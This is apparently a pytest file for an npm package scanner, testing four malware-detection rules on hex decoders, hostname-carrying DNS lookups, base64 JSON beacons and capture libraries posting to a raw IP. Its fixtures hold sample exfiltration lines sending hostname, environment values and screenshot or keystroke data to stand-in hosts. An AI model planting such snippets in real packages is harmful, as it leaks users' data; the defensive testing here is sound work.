"""Four npm behaviour rules written from reading dev-half malware (review 98, doc 34 section 11q): a long hex literal beside a character
decoder, a DNS lookup whose name carries the host or an environment value, a base64 JSON body sent to a hard-coded address, and a capture
library whose package also posts to a raw IP address (a package-scope composite: the parts may sit in different files of one package)."""

from __future__ import annotations

import io
import tarfile
from pathlib import Path

import pytest

from cordon_scanner import Scanner
from cordon_scanner.foundation.config.settings import Config
from cordon_scanner.foundation.models import Severity

HEX_DECODER = "SUSPECT.OBFUSCATION.HEX_DECODER.001"
DNS_NAME = "SUSPECT.EXFIL.DNS_NAME_FROM_HOST.001"
B64_FETCH = "SUSPECT.EXFIL.BASE64_JSON_FETCH.001"
CAPTURE_IP = "SUSPECT.EXFIL.CAPTURE_TO_RAW_IP.001"
LONG_HEX = "ab" * 60


class Kit:
    @staticmethod
    def scan(tmp_path: Path, files: dict[str, str], name: str = "p-1.0.0.tgz") -> list:
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
            for path, text in {"package.json": '{"name":"p","version":"1.0.0","main":"index.js"}', **files}.items():
                data = text.encode()
                info = tarfile.TarInfo("package/" + path)
                info.size = len(data)
                archive.addfile(info, io.BytesIO(data))
        target = tmp_path / name
        target.write_bytes(buffer.getvalue())
        return Scanner(Config.default().with_overrides(use_cache=False)).scan(target).findings

    @staticmethod
    def ids(findings: list) -> set[str]:
        return {f.rule_id for f in findings}


class TestHexDecoder:
    def test_a_long_hex_literal_beside_a_character_decoder_blocks(self, tmp_path: Path) -> None:
        text = f"const h = '{LONG_HEX}';\nfunction d(x) {{ return String.fromCharCode(parseInt(x, 16)); }}\n"
        found = [f for f in Kit.scan(tmp_path, {"log.js": text}) if f.rule_id == HEX_DECODER]
        assert found
        assert found[0].severity >= Severity.HIGH

    @pytest.mark.parametrize(
        "text",
        [
            f"const sha = '{LONG_HEX}';\nconsole.log(sha);\n",
            "const s = String.fromCharCode(65, 66);\nconst h = 'abcdef';\n",
            f"const h = '{LONG_HEX}';\n" + "x = 1;\n" * 800 + "const c = String.fromCharCode(65);\n",
        ],
        ids=["hex-only", "decoder-only", "far-apart"],
    )
    def test_either_part_alone_or_far_apart_is_not_flagged(self, tmp_path: Path, text: str) -> None:
        assert HEX_DECODER not in Kit.ids(Kit.scan(tmp_path, {"log.js": text}))


class TestDnsName:
    def test_a_lookup_whose_name_carries_the_hostname_blocks(self, tmp_path: Path) -> None:
        text = "const dns = require('dns');\nconst os = require('os');\ndns.lookup(os.hostname() + '.x.example.test', () => {});\n"
        assert DNS_NAME in Kit.ids(Kit.scan(tmp_path, {"index.js": text}))

    def test_a_template_with_an_environment_value_blocks(self, tmp_path: Path) -> None:
        text = "const dns = require('dns');\ndns.resolve4(`${process.env.USER}.x.example.test`, () => {});\n"
        assert DNS_NAME in Kit.ids(Kit.scan(tmp_path, {"index.js": text}))

    def test_a_lookup_of_a_fixed_name_beside_the_hostname_is_not_flagged(self, tmp_path: Path) -> None:
        text = "const dns = require('dns');\nconst os = require('os');\nconst h = os.hostname();\ndns.lookup('example.org', () => {});\n"
        assert DNS_NAME not in Kit.ids(Kit.scan(tmp_path, {"index.js": text}))


class TestBase64JsonFetch:
    def test_a_base64_json_body_sent_to_a_fixed_address_blocks(self, tmp_path: Path) -> None:
        text = "const o = { a: 1 };\nfetch('https://x.example.test/c?d=' + btoa(JSON.stringify(o)));\n"
        assert B64_FETCH in Kit.ids(Kit.scan(tmp_path, {"index.js": text}))

    def test_a_local_address_is_not_flagged(self, tmp_path: Path) -> None:
        text = "const o = { a: 1 };\nfetch('http://localhost:3000/c?d=' + btoa(JSON.stringify(o)));\n"
        assert B64_FETCH not in Kit.ids(Kit.scan(tmp_path, {"index.js": text}))

    def test_the_encoding_without_a_fetch_is_not_flagged(self, tmp_path: Path) -> None:
        assert B64_FETCH not in Kit.ids(Kit.scan(tmp_path, {"index.js": "const s = btoa(JSON.stringify({ a: 1 }));\n"}))


class TestCaptureToRawIp:
    CAPTURE = "const shot = require('screenshot-desktop');\nconst keys = require('node-global-key-listener');\nshot();\n"
    UPLOAD = "const axios = require('axios');\naxios.post('http://203.0.113.9:8080/u', { d: 1 });\n"

    def test_parts_split_across_two_files_of_one_package_block(self, tmp_path: Path) -> None:
        found = [f for f in Kit.scan(tmp_path, {"index.js": self.CAPTURE, "utils/api.js": self.UPLOAD}) if f.rule_id == CAPTURE_IP]
        assert found
        assert found[0].severity >= Severity.HIGH

    def test_both_parts_in_one_file_still_block(self, tmp_path: Path) -> None:
        assert CAPTURE_IP in Kit.ids(Kit.scan(tmp_path, {"index.js": self.CAPTURE + self.UPLOAD}))

    def test_the_same_parts_in_two_different_packages_do_not(self, tmp_path: Path) -> None:
        first = Kit.scan(tmp_path, {"index.js": self.CAPTURE}, "a-1.0.0.tgz")
        second = Kit.scan(tmp_path, {"index.js": self.UPLOAD}, "b-1.0.0.tgz")
        assert CAPTURE_IP not in Kit.ids(first) | Kit.ids(second)

    def test_a_post_to_a_named_host_is_not_flagged(self, tmp_path: Path) -> None:
        upload = "const axios = require('axios');\naxios.post('https://api.example.org/u', { d: 1 });\n"
        assert CAPTURE_IP not in Kit.ids(Kit.scan(tmp_path, {"index.js": self.CAPTURE, "api.js": upload}))
